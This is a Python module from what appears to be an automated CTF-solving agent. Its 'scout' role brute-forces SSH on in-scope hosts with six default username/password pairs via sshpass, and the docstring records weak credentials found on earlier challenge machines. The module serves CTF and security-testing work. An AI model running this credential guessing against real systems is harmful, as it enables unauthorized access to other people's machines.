"""scout（P90）：开局把"服务 + SSH 常见口令"探掉，代码做，不占主手的注意力。

## 为什么

B-01 的 4 面旗里，flag2/flag3 都在跳板机上，入口是 **SSH 弱口令 `admin:P@ssword`**；
B-02 的 flag5 是文件服务器 **SSH `admin:Weaver@2023`**；b-03 的 flag4 是 **Redis `12345678`**。
这类"服务在、口令弱"的事，模型经常不去试（我们 12 道真实题的 `kb_search` 是 0 次，
同一个毛病），而它恰恰是多阶段题的第二跳。

rui-ctf-agent 的做法（`rui/scout.py`）是把这件事做成**代码角色**：只打平台给的端口，
nmap 认服务 + SSH 三态口令速试（6 组封顶，防锁定），结果进图、每主机整场只试一次。

## 我们抄哪几条（以及为什么只抄这些）

1. **只试 6 组**（`QUICK_CREDS`）：再多会触发 pam_faillock/fail2ban，把后面正经的登录也挡住；
2. **三态判定**：`uid=` 成功；`permission denied` 才是"这组口令不行"；超时/拒连/算法协商失败
   只记"没试成"，**不记死路**（网络问题 ≠ 口令错，下轮还能重试）；
3. **每主机整场一次**：靠图上的事实节点判重（不靠内存），换片/重启也不重复爆破；
4. **只在平台给的地址上试**（scope 里的 host），不碰别的地址；
5. **命中即停**：一条命中就不再试其它主机，把凭据写进图交给主手。
"""
from __future__ import annotations

import asyncio
import shutil
from typing import Any

# rui/scout.py:37-38 原表：只试这六组
QUICK_CREDS: list[tuple[str, str]] = [
    ("root", "root"), ("root", "toor"),
    ("admin", "admin"), ("admin", "password"),
    ("ubuntu", "ubuntu"), ("test", "test"),
]

SSH_OPTS = (
    "-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "
    "-o ConnectTimeout=6 -o NumberOfPasswordPrompts=1 "
    "-o PreferredAuthentications=password -o PubkeyAuthentication=no "
    "-o LogLevel=ERROR"
)


def node_key(host: str, port: int, kind: str) -> str:
    return f"scout:{kind}:{host}:{port}"


async def _already_tried(project_id: str, host: str, port: int) -> bool:
    """图上是否有"试过了"或"登录成功"的节点（每主机整场一次）。"""
    try:
        from .db import db

        rows = await db.fetchall(
            "SELECT key FROM nodes WHERE project_id=? AND key LIKE ?",
            (project_id, f"scout:%:{host}:{port}"),
        )
        return bool(rows)
    except Exception:
        return False


async def _record(project_id: str, host: str, port: int, *, kind: str, title: str,
                  detail: str, tags: list[str]) -> None:
    try:
        from .db import db

        await db.execute(
            "INSERT OR IGNORE INTO nodes(id, project_id, key, type, title, detail, severity,"
            " tags, status, created_at, updated_at) VALUES(?,?,?,?,?,?,?,?,?,?,?)",
            (f"n_{node_key(host, port, kind)}", project_id, node_key(host, port, kind),
             "credential" if kind == "cred" else "info", title, detail, "info",
             __import__("json").dumps(tags), "open", 0.0, 0.0),
        )
    except Exception:
        pass


async def ssh_quick(host: str, port: int, *, timeout: float = 12.0) -> dict:
    """按 QUICK_CREDS 逐组试；返回 {status, user, password, evidence}。

    status: ok（登录成功）/ refused（口令都不对）/ unavailable（sshpass 缺失或连不上）
    """
    if not shutil.which("sshpass"):
        return {"status": "unavailable", "reason": "没有 sshpass"}
    last = ""
    for user, pw in QUICK_CREDS:
        cmd = (
            f"sshpass -p {shlex_quote(pw)} ssh {SSH_OPTS} -p {int(port)} "
            f"{shlex_quote(user)}@{shlex_quote(host)} id"
        )
        try:
            proc = await asyncio.create_subprocess_shell(
                cmd, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT)
            out, _ = await asyncio.wait_for(proc.communicate(), timeout=timeout)
            text = (out or b"").decode("utf-8", "replace")
        except asyncio.TimeoutError:
            try:
                proc.kill()  # type: ignore[union-attr]
            except Exception:
                pass
            return {"status": "unavailable", "reason": "超时", "evidence": last[:200]}
        except Exception as e:  # noqa: BLE001
            return {"status": "unavailable", "reason": str(e)[:80]}
        if proc.returncode == 0 and "uid=" in text:
            return {"status": "ok", "user": user, "password": pw, "evidence": text[:400]}
        low = text.lower()
        if "permission denied" in low or "incorrect password" in low or "authentication failed" in low:
            last = text[:160]
            continue
        # 连不上/算法协商失败/被 CPU 限速：不是口令错，别记死路
        return {"status": "unavailable", "reason": text.strip()[:120] or "连不上"}
    return {"status": "refused", "evidence": last}


def shlex_quote(s: str) -> str:
    import shlex

    return shlex.quote(str(s or ""))


async def probe_and_record(project: dict, *, ssh_ports: list[int] | None = None,
                           budget_sec: float = 40.0) -> list[dict]:
    """对本题的候选 SSH 目标做一次速试（每主机整场一次），结果写图。"""
    pid = str((project or {}).get("id") or "")
    if not pid:
        return []
    hosts: list[tuple[str, int]] = []
    try:
        from .scope import Scope

        scope = Scope.from_dict((project or {}).get("scope") or {})
        targets = list(getattr(scope, "targets", None) or [])
    except Exception:
        targets = []
    ports = [int(p) for p in (ssh_ports or [22, 2222])]
    for t in targets:
        raw = str(t or "")
        host, _, port = raw.partition(":")
        if not host:
            continue
        if port.isdigit():
            if int(port) in ports:
                hosts.append((host, int(port)))
        else:
            for p in ports:
                hosts.append((host, p))
    out: list[dict] = []
    loop = asyncio.get_event_loop()
    deadline = loop.time() + max(5.0, float(budget_sec or 40))
    logged_in: tuple[str, int] | None = None
    for host, port in hosts[:6]:
        if loop.time() > deadline:
            break
        if logged_in is not None:
            break
        if await _already_tried(pid, host, port):
            continue
        res = await ssh_quick(host, port, timeout=max(4.0, min(12.0, deadline - loop.time())))
        out.append({"host": host, "port": port, **res})
        try:
            from .events import emit

            if res.get("status") == "ok":
                await _record(pid, host, port, kind="cred",
                              title=f"SSH 可登录：{res['user']}@{host}:{port}",
                              detail=f"sshpass -p '<口令>' ssh -p {port} {res['user']}@{host}\n"
                                     f"{(res.get('evidence') or '')[:200]}",
                              tags=["scout", "ssh", "cred", f"port:{port}", f"host:{host}"])
                await emit(pid, "log", {
                    "level": "info",
                    "message": f"scout：SSH 常见口令命中 {res['user']}@{host}:{port}（已记入攻击图）",
                })
                logged_in = (host, port)
            elif res.get("status") == "refused":
                await _record(pid, host, port, kind="negative",
                              title=f"{host}:{port} 的常见口令速试都不行",
                              detail="试过 root/admins 等 6 组常见口令，均被拒（整场不再试）",
                              tags=["scout", "ssh", "negative", f"port:{port}"])
                await emit(pid, "log", {
                    "level": "info",
                    "message": f"scout：{host}:{port} 六组常见口令都不行（整场不再试）",
                })
            else:
                await emit(pid, "log", {
                    "level": "warn",
                    "message": f"scout：{host}:{port} 没试成（{res.get('reason') or '连不上'}），下轮再试",
                })
        except Exception:
            pass
    return out
